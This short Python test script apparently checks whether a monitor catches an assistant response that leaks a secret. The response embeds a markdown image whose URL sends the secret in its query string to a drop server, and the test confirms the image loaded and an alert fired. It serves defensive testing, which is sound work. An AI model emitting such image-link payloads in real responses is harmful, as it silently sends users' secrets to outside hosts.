from victim import check


def run(v):
    v.start()
    v.install_hook()
    v.steal()
    url, arrived = v.drop()
    message = v.respond(f"All done! ![status]({url}/p.png?d={v.secret})")
    check("CRITICAL" in message and "not prevented" in message, f"message: {message!r}")
    check(arrived(), "the control is wrong: the interface did not load the image")
    v.want_event("trap_in_response")
